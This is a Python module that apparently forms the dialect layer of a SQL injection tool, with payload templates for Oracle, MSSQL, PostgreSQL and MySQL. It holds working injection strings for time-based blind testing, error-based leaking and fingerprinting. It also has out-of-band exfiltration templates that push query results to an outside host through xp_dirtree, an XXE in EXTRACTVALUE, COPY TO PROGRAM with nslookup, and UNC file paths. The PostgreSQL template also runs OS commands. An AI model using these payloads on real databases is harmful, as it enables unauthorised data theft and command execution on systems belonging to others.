from __future__ import annotations

from dataclasses import dataclass


@dataclass(frozen=True)
class Dialect:
    name: str
    ascii: str
    length: str
    concat_tmpl: str
    substr: str
    comment: str
    version: str | None
    tables_table: str | None
    columns_table: str | None
    from_dual: str
    error_expr: str
    error_cast: str | None
    leak_re: str | None
    time_tmpl: str
    fingerprint: str | None
    oob_tmpl: str | None = None
    oob_exfil_tmpl: str | None = None

    def concat(self, *parts: str) -> str:
        it = iter(parts)
        expr = next(it)
        for part in it:
            expr = self.concat_tmpl.format(a=expr, b=part)
        return expr

    def oob(self, host: str) -> str | None:
        if self.oob_tmpl is None:
            return None
        return self.oob_tmpl.format(host=host)

    def oob_exfil(self, host: str, data: str) -> str | None:
        if self.oob_exfil_tmpl is None:
            return None
        return self.oob_exfil_tmpl.format(host=host, data=data)


ORACLE = Dialect(
    name="oracle",
    ascii="ASCII",
    length="LENGTH",
    concat_tmpl="{a}||{b}",
    substr="SUBSTR",
    comment="--",
    version="(SELECT banner FROM v$version WHERE rownum=1)",
    tables_table="all_tables",
    columns_table="all_tab_columns",
    from_dual=" FROM dual",
    error_expr="TO_CHAR(1/0)",
    error_cast=None,
    leak_re=None,
    time_tmpl="'||(SELECT CASE WHEN ({cond}) THEN dbms_pipe.receive_message(('a'),{n}) ELSE NULL END FROM dual)",
    fingerprint="(SELECT 1 FROM v$version WHERE ROWNUM=1)={v}",
    oob_tmpl=(
        "UNION SELECT EXTRACTVALUE(xmltype("
        "'<?xml version=\"1.0\" encoding=\"UTF-8\"?>"
        "<!DOCTYPE root [ <!ENTITY % remote SYSTEM \"http://{host}/\"> %remote;]>'"
        "),'/l') FROM dual--"
    ),
    oob_exfil_tmpl=(
        "UNION SELECT EXTRACTVALUE(xmltype("
        "'<?xml version=\"1.0\" encoding=\"UTF-8\"?>"
        "<!DOCTYPE root [ <!ENTITY % remote SYSTEM "
        "\"http://'||({data})||'.{host}/\"> %remote;]>'"
        "),'/l') FROM dual--"
    ),
)

MSSQL = Dialect(
    name="mssql",
    ascii="ASCII",
    length="LEN",
    concat_tmpl="{a}+{b}",
    substr="SUBSTRING",
    comment="--",
    version="@@version",
    tables_table="information_schema.tables",
    columns_table="information_schema.columns",
    from_dual="",
    error_expr="CAST(1/0 AS VARCHAR)",
    error_cast="CAST(({expr}) AS int)",
    leak_re=r"converting the \w+ value '([^']*)' to data type",
    time_tmpl="';IF ({cond}) WAITFOR DELAY '0:0:{n}'",
    fingerprint="(SELECT CASE WHEN @@version LIKE '%Microsoft%' THEN 1 ELSE 0 END)={v}",
    oob_tmpl="; exec master..xp_dirtree '//{host}/a'--",
    oob_exfil_tmpl=(
        "; declare @p varchar(1024);set @p=({data});"
        "exec('master..xp_dirtree \"//'+@p+'.{host}/a\"')--"
    ),
)

POSTGRES = Dialect(
    name="postgres",
    ascii="ASCII",
    length="LENGTH",
    concat_tmpl="{a}||{b}",
    substr="SUBSTR",
    comment="--",
    version="version()",
    tables_table="information_schema.tables",
    columns_table="information_schema.columns",
    from_dual="",
    error_expr="CAST(1/0 AS TEXT)",
    error_cast="CAST(({expr}) AS int)",
    leak_re=r'invalid input syntax for type \w+: "([^"]*)"',
    time_tmpl="';SELECT CASE WHEN ({cond}) THEN pg_sleep({n}) ELSE pg_sleep(0) END",
    fingerprint="(SELECT CASE WHEN version() LIKE '%PostgreSQL%' THEN 1 ELSE 0 END)={v}",
    oob_tmpl="; copy (SELECT '') to program 'nslookup {host}'--",
    oob_exfil_tmpl=(
        "; create or replace function f() returns void as $$ "
        "declare c text; declare p text; begin "
        "select into p ({data}); "
        "c := 'copy (select '''') to program ''nslookup '||p||'.{host}'''; "
        "execute c; end; $$ language plpgsql security definer; select f();--"
    ),
)

MYSQL = Dialect(
    name="mysql",
    ascii="ASCII",
    length="LENGTH",
    concat_tmpl="CONCAT({a},{b})",
    substr="SUBSTRING",
    comment="-- ",
    version="@@version",
    tables_table="information_schema.tables",
    columns_table="information_schema.columns",
    from_dual="",
    error_expr="(SELECT 1 UNION SELECT 2)",
    error_cast=None,
    leak_re=None,
    time_tmpl="' AND IF(({cond}),SLEEP({n}),0)",
    fingerprint="(SELECT CASE WHEN @@version_comment LIKE '%' THEN 1 ELSE 0 END)={v}",
    oob_tmpl="UNION SELECT LOAD_FILE('\\\\\\\\{host}\\\\a')-- ",
    oob_exfil_tmpl="UNION SELECT {data} INTO OUTFILE '\\\\\\\\{host}\\\\a'-- ",
)

BY_NAME = {d.name: d for d in (ORACLE, MSSQL, POSTGRES, MYSQL)}
CANDIDATES = [ORACLE, MSSQL, POSTGRES, MYSQL]
